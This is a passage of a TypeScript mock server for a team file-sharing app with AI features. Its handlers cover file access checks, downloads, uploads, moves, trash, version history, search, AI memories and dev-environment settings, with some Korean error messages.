      return token.includes('bad') ? { ok: false, output: 'HTTP 401: Bad credentials (https://api.github.com/)', refused: null } : { ok: true, output: 'github.com\n  ✓ Logged in to github.com account acme-bot (GH_TOKEN)', refused: null }
    },
    setTeamCliAccess: (c) => { const x = this.teamCliOf(c.params.tool); x.access = c.body.access; return x },
    testTeamCliTool: (c) => {
      const x = this.teamCliOf(c.params.tool)
      x.lastRun = { at: now(), by: c.user.name, command: `${x.id} ${x.id === 'gh' ? 'auth status' : x.id === 'wrangler' ? 'whoami' : 'projects list'}`, exit: 0, refused: false }
      return { ok: true, output: x.id === 'gh' ? 'github.com\n  ✓ Logged in to github.com account acme-bot (GH_TOKEN)\n  - Active account: true\n  - Git operations protocol: https\n  - Token: ••••' : 'Logged in with an API token, associated with acme-bot@example.com.', refused: null }
    },
    removeTeamCliTool: (c) => { this.teamCliOf(c.params.tool); this.teamCli.tools = this.teamCli.tools.filter((x) => x.id !== c.params.tool) },
    myDevEnvSites: (c) => this.devEnvSitesOf(c.user.id),
    removeMyDevEnvSite: (c) => {
      const mine = this.devEnvSitesOf(c.user.id) && this.devEnvSites.get(c.user.id)!
      if (!mine.sites.some((x) => x.host === c.body.host)) fail('not_found', 404)
      mine.sites = mine.sites.filter((x) => x.host !== c.body.host)
      return this.devEnvSitesOf(c.user.id)
    },
    setMyDevEnvFullInternet: (c) => {
      const now_ = this.devEnvSitesOf(c.user.id)
      if (c.body.on && (now_.state !== 'on' || c.body.acceptWarning !== 1)) fail('conflict', 409, 'Accept the Full internet warning first.')
      if (c.body.on && this.devEnvFullTeamOff) fail('conflict', 409, "Your team doesn't allow all sites.")
      this.devEnvSites.get(c.user.id)!.full = c.body.on
      return this.devEnvSitesOf(c.user.id)
    },
    updateDevEnvTeam: (c) => {
      const v = this.devEnvTeamView()
      const b = c.body
      const before = this.devEnvTeam
      const after = { ...before, limits: { ...before.limits, ...(b.limits ?? {}) }, ...(b.extraDomains ? { extraDomains: b.extraDomains } : {}), ...(b.scope ? { scope: b.scope } : {}), ...(b.network ? { network: b.network } : {}), ...(b.enabled !== undefined ? { enabled: b.enabled } : {}) }
      if (after.enabled && !(before.enabled && before.consent?.warningVersion === v.warningVersion) && after.consent?.warningVersion !== v.warningVersion) {
        if (b.acceptWarning !== v.warningVersion) fail('conflict', 409, '먼저 개발 환경 경고를 확인해 주세요.')
        after.consent = { by: { id: c.user.id, name: c.user.name }, at: now(), warningVersion: v.warningVersion }
      }
      this.devEnvTeam = after
      return this.devEnvTeamView()
    },
    // srt: the caller's runs and their cancel (the chat's waiting line, "devqueue" turns)
    myDevEnvRuns: (c) => {
      const srt = this.devEnv?.srt
      if (!srt) fail('not_found', 404)
      return { running: srt!.running.filter((r) => r.by?.id === c.user.id), waiting: srt!.waiting.filter((r) => r.by?.id === c.user.id) }
    },
    stopMyDevEnvRun: (c) => {
      const srt = this.devEnv?.srt
      if (!srt || ![...srt.running, ...srt.waiting].some((r) => r.id === c.params.runId && r.by?.id === c.user.id)) fail('not_found', 404)
      srt!.running = srt!.running.filter((r) => r.id !== c.params.runId)
      srt!.waiting = srt!.waiting.filter((r) => r.id !== c.params.runId)
      return { running: srt!.running.filter((r) => r.by?.id === c.user.id), waiting: srt!.waiting.filter((r) => r.by?.id === c.user.id) }
    },
    // a preview link of the caller's running dev server ("devpreview" turns): about:blank stands in for the preview origin
    previewMyDevEnvRun: (c) => {
      const srt = this.devEnv?.srt
      if (!srt || !srt.running.some((r) => r.id === c.params.runId && r.kind === 'server' && r.by?.id === c.user.id)) throw new Fail('not_found', 404, 'The dev server is not running. Ask the AI to start it again.', undefined, { reason: 'dev_env_preview_not_running' })
      return { url: `about:blank#preview-${c.params.runId}-${(c.body as { port: number }).port}`, expiresAt: new Date(Date.now() + 5 * 60_000).toISOString() }
    },
    listMemories: () => ({ items: this.memories, nextCursor: null }),
    // like server/src/routes/rooms.ts (rooms/ai-grants.ts): the person's own; an unknown id is 404
    listAiAllowances: () => ({ items: this.aiAllowances }),
    // like server/src/routes/rooms.ts (chat/auto-mode.ts): 409 while the team does not let the person use it
    getAutoMode: (c) => this.autoState(c.user),
    setAutoMode: (c) => {
      const b = c.body as { on: boolean }
      if (b.on && !this.autoAvailable(c.user)) fail('conflict', 409, 'Your team does not let you use auto mode.', undefined, { reason: 'auto_mode_off' })
      this.autoModes.set(c.user.id, b.on)
      return this.autoState(c.user)
    },
    deleteAiAllowance: (c) => {
      if (!this.aiAllowances.some((a) => a.id === c.params.id)) fail('not_found', 404)
      this.aiAllowances = this.aiAllowances.filter((a) => a.id !== c.params.id)
      return undefined
    },
    // like server/src/routes/memories.ts: folded to one line, 1–300 characters (the AI's limits), newest first
    createMemory: (c) => {
      const text = String(c.body.text).replace(/\s+/g, ' ').trim()
      if (!text) fail('validation', 400, '기억할 내용을 적어 주세요.', { 'body.text': 'empty' })
      if (text.length > 300) fail('validation', 400, `메모리는 한 줄에 300자까지 쓸 수 있어요(지금 ${text.length}자). 줄여 주세요.`, { 'body.text': 'too long' })
      const m: Memory = { id: uuidv7(), text, sourceChatId: null, createdAt: now() }
      this.memories.unshift(m)
      this.publish({ type: 'memory.changed', data: { change: 'created', memory: m } })
      return { status: 201, body: m }
    },
    updateMemory: (c) => {
      const m = this.memories.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      const text = String(c.body.text).replace(/\s+/g, ' ').trim()
      if (!text) fail('validation', 400, '기억할 내용을 적어 주세요.', { 'body.text': 'empty' })
      if (text.length > 300) fail('validation', 400, `메모리는 한 줄에 300자까지 쓸 수 있어요(지금 ${text.length}자). 줄여 주세요.`, { 'body.text': 'too long' })
      m.text = text
      this.publish({ type: 'memory.changed', data: { change: 'updated', memory: m } })
      return m
    },
    deleteMemory: (c) => {
      this.memories = this.memories.filter((m) => m.id !== c.params.id)
      return undefined
    },
    clearMemories: () => {
      this.memories = []
      return undefined
    },

    tree: (c) => {
      const path = c.query.path ?? ''
      // a guest passes through the top, projects/ and users/ to their project and their own folder, and is listed
      // nothing else there (server/src/policy/access.ts: canList)
      const guest = c.user.role === 'guest'
      const pass = guest && (path === '' || path === 'projects' || path === 'users')
      if (path && !this.files.has(path)) fail('not_found', 404)
      if (this.access(path, c.user) === 'none' && path !== 'secret' && !pass) fail('not_found', 404)
      const kids = [...this.files.entries()].filter(([p]) => (path ? p.startsWith(path + '/') && !p.slice(path.length + 1).includes('/') : !p.includes('/')))
      const entries = kids
        .map(([p, n]) => this.entry(p, n, c.user))
        .filter((e) => !(e.path.startsWith('users/') && e.access === 'none'))
        .filter((e) => !guest || (path === '' ? e.path === 'projects' || e.path === 'users' : e.access !== 'none'))
        .sort((a, b) => (a.type !== b.type ? (a.type === 'folder' ? -1 : 1) : a.name.localeCompare(b.name)))
        // an artifact made from a template (server/src/artifacts/thumb.ts artifactMarks): its viewer id, kind and newest version
        .map((e) => { const d = e.type === 'file' ? this.artifactDocs.find((x) => x.path === e.path) : undefined; return d ? { ...e, artifact: { id: d.id, kind: d.kind ?? 'slides', version: d.versions.length } } : e })
      return { path, access: this.access(path, c.user), entries, nextCursor: null }
    },
    // who can see a folder (server/src/team-files/service.ts audience): the tree's answers, a pass-through folder hidden,
    // and the count only where the caller can write, over this mock's own policy
    folderAudience: (c) => {
      const path = c.query.path ?? ''
      const n = path ? this.files.get(path) : undefined
      if (path && !n) fail('not_found', 404)
      if (n && n.type !== 'folder') fail('validation', 400, '폴더가 아니에요.', { path: 'not a folder' })
      const access = this.access(path, c.user)
      if (access === 'none') fail('not_found', 404)
      // a plugin's managed folder (POST /__test/managed): no write passes there, so no count, as on the server
      if (access !== 'write' || [...this.pluginManaged].some((m) => path === m || path.startsWith(m + '/'))) return { path, access }
      const active = this.users.filter((u) => u.status === 'active')
      // with folder rules on the way up (Admin › 폴더 권한 here), the server's own RuleSet counts, so the count agrees
      // with the admin's people list; otherwise this mock's simple policy
      const ruled = this.folders.some((f) => f.rules.length > 0 && (f.path === '' || path === f.path || path.startsWith(f.path + '/')))
      const rules = ruled ? this.explainRules() : null
      const reads = (u: User) => (rules ? rules.access(this.explainPrincipal(u), segsOf(path)) : this.access(path, u)) !== 'none'
      const readers = active.filter(reads)
      const people = readers.length
      // apart for the owner and admins only (server/src/team-files/service.ts audience)
      return { path, access, people, everyone: people === active.length, ...(c.user.role !== 'member' ? { split: this.splitOf(readers, reads) } : {}) }
    },
    content: (c) => {
      const n = this.files.get(c.query.path!)
      if (!n || n.type !== 'file' || this.access(c.query.path!, c.user) === 'none') fail('not_found', 404)
      return { path: c.query.path, size: n!.data!.byteLength, mtime: n!.mtime, sha256: new Bun.CryptoHasher('sha256').update(n!.data!).digest('hex'), mime: mimeOf(c.query.path!), binary: false, content: dec.decode(n!.data!), truncated: false, access: this.access(c.query.path!, c.user) }
    },
    saveContent: (c) => {
      let path: string = c.body.path
      if (this.access(path, c.user) !== 'write') fail('forbidden', 403)
      let conflict = false
      const cur = this.files.get(path)?.data
      if (cur && (c.body.baseSha256 === null || c.body.baseSha256 !== new Bun.CryptoHasher('sha256').update(cur).digest('hex'))) {
        conflict = true
        path = path.replace(/(\.[^.]+)?$/, (ext) => ` (충돌 사본 - ${c.user.name})${ext}`)
      }
      this.putFile(path, c.body.content)
      return { path, conflict, entry: this.entry(path, this.files.get(path)!, c.user) }
    },
    hwpPreview: async (c) => {
      const n = this.files.get(c.query.path!)
      if (!n || n.type !== 'file' || this.access(c.query.path!, c.user) === 'none') fail('not_found', 404)
      // the HWP Preview plugin installed and turned off: refused like the server's disabled renderer (not installed at
      // all, the mock still renders, so the other previews need no install step)
      if (this.plugins.installed.some((p) => p.id === 'app.trina.hwp-preview' && !p.enabled)) throw new Fail('unavailable', 503, undefined, undefined, { reason: 'disabled' })
      try {
        const r = await (await hwpEngine).render(Buffer.from(n!.data!), c.query.path!.endsWith('.hwpx') ? 'hwpx' : 'hwp', Number(c.query.page))
        return { ...r.meta, id: crypto.randomUUID(), png: r.bytes.toString('base64') }
      } catch (e) { throw new Fail('unavailable', 503, undefined, undefined, { reason: e && typeof e === 'object' && 'reason' in e ? String(e.reason) : 'engine' }) }
    },
    download: (c) => {
      const n = this.files.get(c.query.path!)
      if (!n || n.type !== 'file' || this.access(c.query.path!, c.user) === 'none') fail('not_found', 404)
      // an HTML file's preview (lib/frame-files.ts): like server/src/team-files/embed.ts, only a file everyone who can
      // read the page can read too
      const embedIn = c.query.embedIn as string | undefined
      if (embedIn !== undefined) {
        if (!this.files.has(embedIn) || this.access(embedIn, c.user) === 'none') fail('not_found', 404)
        if (this.users.some((u) => u.status === 'active' && this.access(embedIn, u) !== 'none' && this.access(c.query.path!, u) === 'none'))
          throw new Fail('forbidden', 403, undefined, undefined, { reason: 'embed_narrower' })
      }
      const data = n!.data!
      const headers: Record<string, string> = { 'content-type': mimeOf(c.query.path!) ?? 'application/octet-stream', 'content-disposition': 'attachment', 'accept-ranges': 'bytes', 'x-content-type-options': 'nosniff', 'content-security-policy': "sandbox; default-src 'none'" }
      // one "bytes=a-b" range, like server/src/team-files/download.ts: the players read a file in parts to seek
      const m = /^bytes=(\d*)-(\d*)$/.exec(c.req.headers.get('range') ?? '')
      if (m && (m[1] || m[2])) {
        const size = data.byteLength
        const start = m[1] ? Number(m[1]) : Math.max(0, size - Number(m[2]))
        const end = m[1] && m[2] ? Math.min(Number(m[2]), size - 1) : size - 1
        if (start >= size || start > end) return new Response(null, { status: 416, headers: { ...headers, 'content-range': `bytes */${size}` } })
        return new Response(data.subarray(start, end + 1) as unknown as BodyInit, { status: 206, headers: { ...headers, 'content-range': `bytes ${start}-${end}/${size}`, 'content-length': String(end - start + 1) } })
      }
      return new Response(data as unknown as BodyInit, { headers: { ...headers, 'content-length': String(data.byteLength) } })
    },
    // folder sync (shared/src/api/sync-history.ts): no synced folders in the mock; the Files screen asks for them
    syncFolders: () => ({ folders: [] }),
    // before an upload asks Replace or keep both (server/src/team-files/service.ts namesTaken): the names the folder holds
    // already, compared without case, with the name on disk
    namesTaken: (c) => {
      const folder = String(c.body.folder ?? '')
      // like the server (team-files/errors.ts): missing or not readable is not_found (hidden folders do not leak),
      // read-only is forbidden, a file is validation (not_folder)
      const node = folder ? this.files.get(folder) : null
      if (folder && (!node || this.access(folder, c.user) === 'none')) fail('not_found', 404)
      if (folder && this.access(folder, c.user) !== 'write') fail('forbidden', 403)
      if (node && node.type !== 'folder') fail('validation', 400, undefined, { folder: 'not a folder' })
      const here = new Map<string, { name: string; type: 'file' | 'folder' }>()
      for (const [p, n] of this.files) {
        const cut = p.lastIndexOf('/')
        if ((cut < 0 ? '' : p.slice(0, cut)) !== folder || this.access(p, c.user) === 'none') continue
        const name = p.slice(cut + 1)
        here.set(name.normalize('NFC').toLowerCase(), { name, type: n.type })
      }
      const taken = (c.body.names as string[]).flatMap((name) => { const h = here.get(name.normalize('NFC').toLowerCase()); return h ? [{ name, existing: h.name, type: h.type }] : [] })
      return { taken }
    },
    // the Files grid's thumbnail (server/src/routes/files.ts thumb): the picture itself (the server makes a 640 px copy),
    // after the read check; another kind 503 no_preview, a download-only file 503 quarantined, another site 403
    thumb: (c) => {
      const site = c.req.headers.get('sec-fetch-site')
      if (site !== null && site !== 'same-origin') fail('forbidden', 403, undefined, undefined, { reason: 'cross_site' })
      const p = c.query.path!
      const n = this.files.get(p)
      if (!n || this.access(p, c.user) === 'none') fail('not_found', 404)
      if (n!.type !== 'file') fail('validation', 400, '폴더예요.')
      if (this.downloadOnly.has(p)) fail('unavailable', 503, undefined, undefined, { reason: 'quarantined' })
      // an artifact: the first page of its newest version (server/src/artifacts/thumb.ts), or none (no renderer yet)
      const doc = this.artifactDocs.find((d) => d.path === p)
      if (doc) {
        if (!doc.thumb) fail('unavailable', 503, undefined, undefined, { reason: 'no_preview' })
        return new Response(doc.thumb as unknown as BodyInit, { headers: { 'content-type': 'image/png', 'content-length': String(doc.thumb!.byteLength), 'cache-control': 'private, no-cache', 'x-content-type-options': 'nosniff', 'content-security-policy': "default-src 'none'; sandbox" } })
      }
      const type = mimeOf(p)
      if (!type || !/^image\/(png|jpeg|gif|webp|bmp)$/.test(type)) fail('unavailable', 503, undefined, undefined, { reason: 'no_preview' })
      return new Response(n!.data! as unknown as BodyInit, { headers: { 'content-type': type!, 'content-length': String(n!.data!.byteLength), 'cache-control': 'private, no-cache', 'x-content-type-options': 'nosniff', 'content-security-policy': "default-src 'none'; sandbox" } })
    },
    // "PDF로 저장" (server/src/team-files/html-pdf-save.ts): a one-page stand-in PDF next to the page, " (2)" when taken;
    // a folder the person cannot write: 403, and the panel downloads it instead
    saveHtmlPdf: (c) => {
      const page: string = c.body.path
      const n = this.files.get(page)
      if (!n || n.type !== 'file' || this.access(page, c.user) === 'none') fail('not_found', 404)
      if (!/\.html?$/i.test(page)) fail('validation', 400, 'HTML 파일만 PDF로 저장할 수 있어요.')
      if (!this.htmlPdf) fail('unavailable', 503, '이 서버에는 HTML을 PDF로 만드는 브라우저가 없어요. 관리자에게 알려 주세요.', undefined, { reason: 'unavailable' })
      const folder = page.includes('/') ? page.slice(0, page.lastIndexOf('/')) : ''
      if (this.access(folder, c.user) !== 'write') fail('forbidden', 403, '읽기 전용이라 바꿀 수 없어요.', undefined, { reason: 'read_only' })
      // a page that names a finance file: the PDF would let more people see it (html-pdf-save.ts htmlPdfWider)
      if (/finance\//.test(dec.decode(n!.data!))) fail('forbidden', 403, '이 페이지에 들어가는 파일 중 이 폴더를 보는 사람 모두가 볼 수는 없는 파일이 있어서 여기에 저장하지 않았어요.', undefined, { reason: 'wider_audience' })
      let out = page.replace(/\.[^./]+$/, '') + '.pdf'
      for (let i = 2; this.files.has(out); i++) out = `${page.replace(/\.[^./]+$/, '')} (${i}).pdf`
      this.putFile(out, MOCK_PDF)
      this.htmlPdfCalls.push({ path: page, how: 'save' })
      return { status: 201, body: { entry: this.entry(out, this.files.get(out)!, c.user), pages: 1, blocked: /https?:\/\//.test(dec.decode(n!.data!)) ? 1 : 0, scripts: /<script\b/i.test(dec.decode(n!.data!)) } }
    },
    downloadHtmlPdf: (c) => {
      // like the server: only this app starts a print (Fetch Metadata)
      const site = c.req.headers.get('sec-fetch-site')
      if (site !== null && site !== 'same-origin') fail('forbidden', 403, 'PDF는 이 앱에서만 만들 수 있어요.', undefined, { reason: 'cross_site' })
      const page = c.query.path!
      const n = this.files.get(page)
      if (!n || n.type !== 'file' || this.access(page, c.user) === 'none') fail('not_found', 404)
      if (!this.htmlPdf) fail('unavailable', 503, undefined, undefined, { reason: 'unavailable' })
      this.htmlPdfCalls.push({ path: page, how: 'download' })
      const bytes = enc.encode(MOCK_PDF)
      return new Response(bytes as unknown as BodyInit, { headers: { 'content-type': 'application/pdf', 'content-length': String(bytes.byteLength), 'content-disposition': `attachment; filename*=UTF-8''${encodeURIComponent(page.split('/').pop()!.replace(/\.[^./]+$/, '') + '.pdf')}`, 'x-content-type-options': 'nosniff' } })
    },
    upload: (c) => {
      const folder: string = c.body.folder
      if (this.access(folder, c.user) !== 'write') fail('forbidden', 403)
      const name = c.body.name ?? c.file!.name
      let path = folder ? `${folder}/${name}` : name
      if (this.files.has(path)) path = path.replace(/(\.[^.]+)?$/, (ext: string) => ` (2)${ext}`)
      return (async () => {
        const data = new Uint8Array(await c.file!.arrayBuffer())
        await this.uploadAnswer()
        this.putFile(path, data)
        this.publish({ type: 'files.changed', data: { changes: [{ path, action: 'create', by: { id: c.user.id, name: c.user.name }, turnId: null }] } })
        return { status: 201, body: this.entry(path, this.files.get(path)!, c.user) }
      })()
    },
    mkdir: (c) => {
      if (this.files.has(c.body.path)) fail('conflict', 409)
      this.files.set(c.body.path, { type: 'folder', mtime: now() })
      return { status: 201, body: this.entry(c.body.path, this.files.get(c.body.path)!, c.user) }
    },
    move: (c) => {
      const from: string = c.body.from
      const n = this.files.get(from) ?? fail('not_found', 404)
      if (this.access(from, c.user) !== 'write') fail('forbidden', 403)
      let to: string = c.body.to
      if (to === from) return { entry: this.entry(from, n, c.user) }
      if (this.files.has(to)) {
        if (c.body.onExists !== 'rename') fail('conflict', 409)
        to = this.freePath(to)
      }
      if (this.access(parentOf(to), c.user) !== 'write') fail('forbidden', 403)
      // like server/src/team-files/service.ts: into the mover's own users/<id>/ while other people can read it now
      const own = `users/${c.user.id}/`
      if (to.startsWith(own) && !from.startsWith(own) && !c.body.confirm) {
        const lost = this.users.filter((u) => u.id !== c.user.id && this.access(from, u) !== 'none' && this.access(to, u) === 'none').length
        if (lost > 0) throw new Fail('conflict', 409, undefined, undefined, { reason: 'audience_narrowed', lostViewers: lost })
      }
      for (const [p, v] of [...this.files.entries()]) {
        if (p === from || p.startsWith(from + '/')) {
          this.files.delete(p)
          this.files.set(to + p.slice(from.length), v)
        }
      }
      const into = parentOf(to)
      if (into !== parentOf(from)) this.moveRecent.set(c.user.id, [into, ...(this.moveRecent.get(c.user.id) ?? []).filter((x) => x !== into)].slice(0, 10))
      return { entry: this.entry(to, n, c.user) }
    },
    // share by copying (server/src/team-files/service.ts copy): files only; dryRun counts who would see it in addition
    copy: (c) => {
      const from: string = c.body.from
      const n = this.files.get(from)
      if (!n || this.access(from, c.user) === 'none') return fail('not_found', 404)
      if (n.type !== 'file') fail('validation', 400, 'a folder cannot be copied')
      let to: string = c.body.to
      const parent = parentOf(to)
      if (parent && this.files.get(parent)?.type !== 'folder') fail('not_found', 404)
      if (this.access(parent, c.user) !== 'write') fail('forbidden', 403)
      const viewersAdded = this.users.filter((u) => u.id !== c.user.id && this.access(to, u) !== 'none' && this.access(from, u) === 'none').length
      if (c.body.dryRun) return { viewersAdded }
      if (this.files.has(to)) {
        if (c.body.onExists === 'fail') fail('conflict', 409)
        if (c.body.onExists === 'rename') to = this.freePath(to)
      }
      this.putFile(to, n.data!)
      return { path: to, sha256: sha256Hex(n.data!) }
    },
    remove: (c) => {
      const n = this.files.get(c.query.path!) ?? fail('not_found', 404)
      this.files.delete(c.query.path!)
      const item = { id: uuidv7(), originalPath: c.query.path!, size: n.data?.byteLength ?? 0, deletedBy: { id: c.user.id, name: c.user.name }, turnId: null, deletedAt: now(), purgeAt: new Date(Date.now() + this.settings.trashRetentionDays * 86400_000).toISOString(), ...(n.type === 'folder' ? { type: 'folder' as const } : {}), node: n }
      this.trash.push(item)
      // a team skill's file or folder in the trash is a change of 팀 스킬 › 최근 변경 (server/src/skills/changes.ts)
      if (c.query.path!.startsWith('skills/')) this.skillChange({ id: uuidv7(), at: now(), actor: { id: c.user.id, name: c.user.name }, path: c.query.path!, change: 'delete', from: null, byAi: false, kind: n.type === 'folder' ? 'folder' : null })
      return { trashId: item.id, purgeAt: item.purgeAt }
    },
    history: (c) => {
      const f = this.files.get(c.query.path!)
      const items = this.versions.filter((v) => v.path === c.query.path)
      const ai = this.aiCurrent.get(c.query.path!)
      const current = f?.data ? { version: Math.max(0, ...items.map((v) => v.version)) + 1, sha256: sha256Hex(f.data), size: f.data.byteLength, author: { id: 'olga', name: 'Olga' }, turnId: ai === undefined ? null : uuidv7(), at: f.mtime, ...(ai ? { chatId: ai } : {}) } : null
      const events = current ? [{ id: 1, at: f!.mtime, kind: 'edited' as const, by: current.author, turnId: null, path: c.query.path!, from: null, size: current.size }] : []
      return { path: c.query.path, items, currentSha256: current?.sha256 ?? null, canRestore: this.access(c.query.path!, c.user) === 'write', current, events }
    },
    versionDownload: (c) => {
      const v = this.versions.find((x) => x.id === c.params.versionId) ?? fail('not_found', 404)
      return new Response(`version ${v.version}`, { headers: { 'content-disposition': 'attachment' } })
    },
    restoreVersion: (c) => {
      const v = this.versions.find((x) => x.id === c.body.versionId) ?? fail('not_found', 404)
      if (this.access(v.path, c.user) !== 'write') fail('forbidden', 403)
      this.versions.push({ ...v, id: uuidv7(), version: this.versions.filter((x) => x.path === v.path).length + 1, kind: 'restore', createdAt: now(), author: { id: c.user.id, name: c.user.name }, savedBy: null, savedTurnId: null })
      return { path: v.path, conflict: false, entry: this.entry(v.path, this.files.get(v.path)!, c.user) }
    },
    // like server/src/team-files/service.ts trash(): newest first, `mine` (deleted by the caller), only what the caller
    // could restore (write access to the original path; another person's users/<id> never, for every role, the owner
    // included: trashVisible), pages by `cursor` (the last id of the page before)
    trash: (c) => {
      const mine = c.query.mine === '1' || c.query.mine === 'true'
      const limit = Math.min(Number(c.query.limit ?? 50) || 50, 200)
      const all = [...this.trash]
        .sort((a, b) => (a.id < b.id ? 1 : a.id > b.id ? -1 : 0))
        .filter((x) => (!mine || x.deletedBy?.id === c.user.id) && this.trashRestorable(x.originalPath, c.user))
        .filter((x) => !c.query.cursor || x.id < c.query.cursor)
      const page = all.slice(0, limit).map(({ node: _n, ...t }) => t)
      // a team project's own folder in the trash is one row, named as the project, for the owner, admins and its creator
      // while a member (team-files/service.ts trashVisible; QA TC-1061, TC-1062): on the first page
      const projects = c.query.cursor ? [] : this.projectTrashRows(c.user).filter((x) => !mine || x.deletedBy?.id === c.user.id)
      return { items: [...projects, ...page], nextCursor: all.length > limit ? page[page.length - 1]!.id : null }
    },
    restoreTrash: (c) => {
      const pt = this.projects.find((p) => this.trashMeta.get(p.id)?.trashId === c.params.id && p.inTrash)
      if (pt) {
        if (!this.projectMayRestore(pt, c.user)) fail('not_found', 404)
        for (const [k, n] of this.trashedProjects.get(pt.id)!) this.files.set(k, n)
        this.trashedProjects.delete(pt.id)
        pt.inTrash = false
        return { entry: this.entry(pt.folderPath, this.files.get(pt.folderPath) ?? { type: 'folder', mtime: now() }, c.user) }
      }
      const t = this.trash.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      if (!this.trashRestorable(t.originalPath, c.user)) fail('not_found', 404)
      this.trash = this.trash.filter((x) => x.id !== t.id)
      // a taken name gets " (restored)" (the server: in the team's language), as another copy of it came back first
      const to = this.files.has(t.originalPath) ? t.originalPath.replace(/(\.[^./]+)?$/, (ext: string) => ` (restored)${ext}`) : t.originalPath
      this.files.set(to, t.node)
      return { entry: this.entry(to, t.node, c.user) }
    },
    attachTeamFile: (c) => {
      const path: string = c.body.path
      const n = this.files.get(path)
      if (!n || n.type !== 'file' || this.access(path, c.user) === 'none') fail('not_found', 404)
      const name = path.slice(path.lastIndexOf('/') + 1)
      const mime = mimeOf(path) ?? 'application/octet-stream'
      const a: Attachment & { data: Uint8Array } = {
        id: uuidv7(), name, path, size: n!.data!.byteLength, mime, kind: mime.startsWith('image/') ? 'image' : 'text', source: 'team',
        sha256: new Bun.CryptoHasher('sha256').update(n!.data!).digest('hex'), data: n!.data!,
      }
      this.attachments.set(a.id, a)
      return { status: 201, body: (({ data: _d, ...rest }) => rest)(a) }
    },
    // a chip taken out before sending (server/src/uploads/team-refs.ts discard): a shared chat's computer upload, never
    // sent and still where it was saved, goes to the trash; anything else stays
    discardAttachment: (c) => {
      const a = this.attachments.get(c.params.id!) ?? fail('not_found', 404)
      const saved = this.savedUploads.get(a.id)
      if (saved && saved.by !== c.user.id) fail('not_found', 404)
      if (this.messages.some((m) => m.attachments?.some((x) => x.id === a.id))) return { trashed: false }
      this.attachments.delete(a.id)
      this.savedUploads.delete(a.id)
      const path = saved?.path
      const n = path ? this.files.get(path) : undefined
      if (!path || !n || n.type !== 'file') return { trashed: false }
      this.files.delete(path)
      this.trash.push({ id: uuidv7(), originalPath: path, size: n.data?.byteLength ?? 0, deletedBy: { id: c.user.id, name: c.user.name }, turnId: null, deletedAt: now(), purgeAt: new Date(Date.now() + this.settings.trashRetentionDays * 86400_000).toISOString(), node: n })
      return { trashed: true }
    },
    findFiles: (c) => {
      // names and the query in NFC, like the server (team-files/find.ts): a name saved by a Mac (NFD) matches too
      const q = String(c.query.q ?? '').normalize('NFC').toLowerCase()
      const base = String(c.query.path ?? '')
      const items = [...this.files.entries()]
        // like the server (policy/authorize.ts visiblePath): download-only files are not search hits
        // folders too when asked (⌘K: folders=1), first, like the server
        .filter(([p, n]) => (n.type === 'file' || (c.query.folders === '1' && n.type === 'folder')) && !this.downloadOnly.has(p) && (!base || p.startsWith(base + '/')) && p.slice(p.lastIndexOf('/') + 1).normalize('NFC').toLowerCase().includes(q) && this.access(p, c.user) !== 'none' && !(p.startsWith('users/') && !p.startsWith(`users/${c.user.id}/`)))
        .sort(([, a], [, b]) => (a.type === b.type ? 0 : a.type === 'folder' ? -1 : 1))
        .map(([p, n]) => this.entry(p, n, c.user))
      return { items: items.slice(0, Number(c.query.limit ?? 50)), truncated: false }
    },
    // like server/src/team-files/content-search.ts: the lines that contain q (any case) in the text files the caller can
    // read
    searchFileContents: (c) => {
      const q = String(c.query.q ?? '').trim().normalize('NFC')
      const base = String(c.query.path ?? '')
      if (base && (!this.files.has(base) || this.access(base, c.user) === 'none' || this.files.get(base)!.type !== 'folder')) fail('not_found', 404)
      const visible = [...this.files.entries()].filter(([p, n]) => n.type === 'file' && !this.downloadOnly.has(p) && (!base || p.startsWith(base + '/')) && this.access(p, c.user) !== 'none' && !(p.startsWith('users/') && !p.startsWith(`users/${c.user.id}/`)))
      const cut = (text: string, at: number) => { const s = Math.max(0, Math.min(at - 50, text.length - 160)); return (s > 0 ? '…' : '') + text.slice(s, s + 160) + (s + 160 < text.length ? '…' : '') }
      const items: { path: string; name: string; line: number; snippet: string }[] = []
      for (const [p, n] of visible) {
        if (!/\.(md|txt|csv|html|json)$/i.test(p)) continue
        // like the server: the raw line matches first; an HTML file's line is then shown as its text, and a match only in
        // the markup is no line (server: htmlLineText)
        const html = /\.html?$/i.test(p)
        const asText = (l: string) => l.replace(/<(script|style)\b[^>]*>[^<]*<\/\1>/gi, '').replace(/<[^>]*>/g, ' ').replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&amp;/g, '&').replace(/\s+/g, ' ').trim()
        dec.decode(n.data!).split('\n').map((l) => (html && l.toLowerCase().includes(q.toLowerCase()) ? asText(l) : l)).forEach((line, i) => { const at = line.toLowerCase().indexOf(q.toLowerCase()); if (at >= 0 && items.length < Number(c.query.limit ?? 50)) items.push({ path: p, name: p.slice(p.lastIndexOf('/') + 1), line: i + 1, snippet: line.length > 160 ? cut(line, at) : line }) })
      }
      return { items, truncated: false, timedOut: false, indexing: 0, notQueued: 0, retryLater: 0, longSkipped: 0 }
    },
    // the Move picker's suggestions (server/src/team-files/move-suggest.ts), short: a folder the person can write whose
    // name is in the file's name; recent = folders they moved into here
    moveSuggestions: (c) => {
      const paths: string[] = c.body.paths
      for (const p of paths) if (!this.files.has(p) || this.access(p, c.user) === 'none') fail('not_found', 404)
      const from = new Set(paths.map(parentOf))
      const pattern = (p: string) => p.slice(p.lastIndexOf('/') + 1).toLowerCase().replace(/\d+/g, '#')
      const writable = (p: string) => this.files.get(p)?.type === 'folder' && this.access(p, c.user) === 'write' && !from.has(p) && !p.startsWith('skills')
      const suggested = [...this.files.keys()]
        .filter((p) => writable(p) && p.slice(p.lastIndexOf('/') + 1).length >= 2)
        .filter((p) => { const n = p.slice(p.lastIndexOf('/') + 1).toLowerCase(); return paths.every((f) => this.files.get(f)?.type === 'file' && f.slice(f.lastIndexOf('/') + 1).toLowerCase().includes(n)) })
        .filter((p) => !paths.some((f) => this.moveDismissed.has(`${c.user.id}|${p}|${pattern(f)}`)))
        .slice(0, 3).map((p) => ({ path: p, confidence: 0.9 }))
      const recent = (this.moveRecent.get(c.user.id) ?? []).filter((p) => writable(p) && !suggested.some((s) => s.path === p)).slice(0, 3).map((p) => ({ path: p }))
      return { suggested, recent }
    },
    dismissMoveSuggestion: (c) => {
      for (const p of c.body.paths as string[]) {
        if (!this.files.has(p) || this.access(p, c.user) === 'none') fail('not_found', 404)
        this.moveDismissed.add(`${c.user.id}|${c.body.folder}|${p.slice(p.lastIndexOf('/') + 1).toLowerCase().replace(/\d+/g, '#')}`)
      }
    },
